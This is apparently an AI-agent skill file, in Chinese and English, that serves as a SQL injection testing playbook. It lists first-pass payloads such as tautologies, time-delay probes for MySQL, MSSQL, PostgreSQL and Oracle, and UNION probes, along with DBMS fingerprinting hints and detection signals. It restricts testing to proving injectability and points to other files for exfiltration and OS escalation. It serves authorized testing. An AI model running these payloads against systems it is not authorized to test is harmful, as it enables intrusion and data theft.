---
name: sqli-sql-injection
description: >-
  SQL injection playbook. Use when input reaches SQL queries, authentication logic, sorting, filtering, reporting, or DB-specific blind and out-of-band execution paths.
---
> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整 SQL 注入载荷构造、各数据库利用命令、OOB 外带、绕过技巧与 CVE 利用见 `references/sqli_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 路由 · 指纹识别 · 检测要点 · 测试清单）。具体载荷/命令/利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：① **先判"可注入点"再谈载荷**：GET/POST 参数、Cookie、HTTP 头（`User-Agent`/`Referer`/`X-Forwarded-For`）、JSON 字段、排序/分页参数（`order by`/`sort`）、文件名参数（`file=xx`）——**头与排序位最常被漏**。
> ② **先探测再破坏**：布尔盲注（`and 1=1` / `and 1=2` 对比响应差异）是最低风险起点；用 `diff.autoBaseline {"request":…,"samples":5,"ignorePatterns":[…]}` 拿稳定基线并抑制时间戳/随机数噪声，避免误判。
> ③ **变形清单（逐个试，不是乱试）**：引号闭合（`'`/`"`）、URL 编码/双重编码、宽字节 `%df'`、括号包裹（`()%20`）、注释（`-- `、`#`、`/**/`）、**换行/截断**（`%23`、`%0a`）、`order by` 换整数、报错注入（`extractvalue`/`updatexml`）、`having`/`group by` 绕过。
> ④ **判成功信号**：**同类请求在同一条件下响应稳定出现两组不同结果**——用 `packet.diff {"id1":…,"id2":…,"side":"response"}` 或 F5 `diff.autoBaseline` 比对；`match:"…"` 只回命中片段省 token。
> ⑤ **快速广度**：`intruder.run` 带变形列表批量跑（模板里 `§` 标载荷位，`mode:"sniper"`，`onlyAnomalies` 只看异常）；需要覆盖率高再上 F9 `handoff.tool {"tool":"sqlmap","mode":"detect"}` 取证。
> ⑥ **失败换维度**：当前参数无注入时换**维度**：换参数位置（头/排序/文件名）→ 换接口 → 换框架特征（PHP 单引号 vs Java 双引号 vs 数字型无需引号）→ 看是否有 WAF 静默拦截（浏览器手重放排除）。
> ⑦ **红线**：只证明"可注入"，**禁 `--dump`/`--sql-shell`/`--os-shell`/读数据**；一律 `LIMIT 1` 或布尔盲注验证（§0.2）。


**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）
- **触发关键词**：SQL 查询注入、认证逻辑、排序/过滤、盲注与带外
- **核心检测**：
```text
' or 1=1--
'; WAITFOR DELAY '0:0:5'--
```
- **验证要点**：
  - 测试所有参数类型（URL 查询、POST 体、JSON、XML、HTTP 头）
  - 用 `'` vs `''` 观察页面差异判断字符串注入点
  - 用 `1` vs `1-1` 判断数值型算术求值
  - `1=1` vs `1=2` 变化判断布尔盲注
  - 时间延迟 `' WAITFOR DELAY '0:0:5'--` 判断盲注/时间型

# SKILL: SQL Injection — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Advanced SQLi techniques. Assumes basic UNION/error/boolean-blind fundamentals known. Focuses on: per-database exploitation, out-of-band exfiltration, second-order injection, parameterized query bypass scenarios, filter evasion, and escalation to OS. For real-world CVE cases, SMB/DNS OOB exfiltration, INSERT/UPDATE injection patterns, and framework-specific exploitation (ThinkPHP, Django GIS), load the companion [SCENARIOS.md](./SCENARIOS.md).

## 0. QUICK START

### Extended Scenarios

Also load [SCENARIOS.md](./SCENARIOS.md) when you need:
- SMB out-of-band exfiltration via `LOAD_FILE` + UNC paths (Windows MySQL)
- KEY injection / URI injection / non-parameter injection points
- INSERT/DELETE/UPDATE statement injection differences
- ThinkPHP5 array key injection (`updatexml` error-based)
- Django GIS Oracle `utl_inaddr.get_host_name` CVE
- ORDER BY / LIMIT injection techniques

如果只是刚确认可疑 SQL sink，不要先加载额外的 payload skill，直接在这里完成第一轮验证。

### First-pass payload families

| Situation | Start With | Why |
|---|---|---|
| Login or boolean branch | `' or 1=1--` | Fast signal on auth or conditional checks |
| Numeric parameter | `1 or 1=1` | Avoid quote dependency |
| ORDER BY / sorting | `1,2,3` then `1 desc--` | Good for structural probing |
| Visible SQL errors | `'` then DBMS-specific error probes | Error text gives DBMS clues |
| No visible output | time-based payloads | Stable fallback for blind targets |
| Heavy filtering / WAF | polyglot or whitespace-free variants | Expands parser confusion surface |

### Small, stable first-pass set

```text
'
' or 1=1--
' or '1'='1'--
1 or 1=1
') or ('1'='1
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
'||(SELECT pg_sleep(5))--
1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)
' order by 1--
' union select null--
```

### DBMS routing hints

| Clue | Likely DBMS | Good Next Move |
|---|---|---|
| `You have an error in your SQL syntax` | MySQL | try `SLEEP()` and `@@version` |
| `Microsoft OLE DB Provider` | MSSQL | try `WAITFOR DELAY` |
| `PG::` / `PostgreSQL` | PostgreSQL | try `pg_sleep()` |
| `ORA-` prefix | Oracle | pivot to out-of-band or XML features |
| SQLite errors, local apps | SQLite | focus on boolean/UNION and file-backed behavior |

---

## 1. DETECTION — SUBTLE INDICATORS

Most SQLi is found by **behavioral differences**, not errors:

| Signal | Meaning |
|---|---|
| Page loads differently with `'` vs `''` | String context injection point |
| Numeric: `1` vs `1-1` vs `2-1` returns same | Arithmetic evaluated |
| `1=1` vs `1=2` in condition changes result | Boolean-based injection |
| SELECT with ORDER BY N: column count enumeration | UNION prep |
| Time delay: `'; WAITFOR DELAY '0:0:5'--` | Blind/time-based |
| 500 error on `'`, 200 on `''` | Unhandled exception = SQLi |
| Different HTTP response size | Boolean blind indicator |

**Critical**: test in ALL parameter types — URL query, POST body, JSON fields, XML values, HTTP headers (X-Forwarded-For, User-Agent, Referer, Cookie values).
> 具体 SQL 注入载荷 / 命令 / 利用步骤见 `references/sqli_details.md`（需要时显式 Read）。
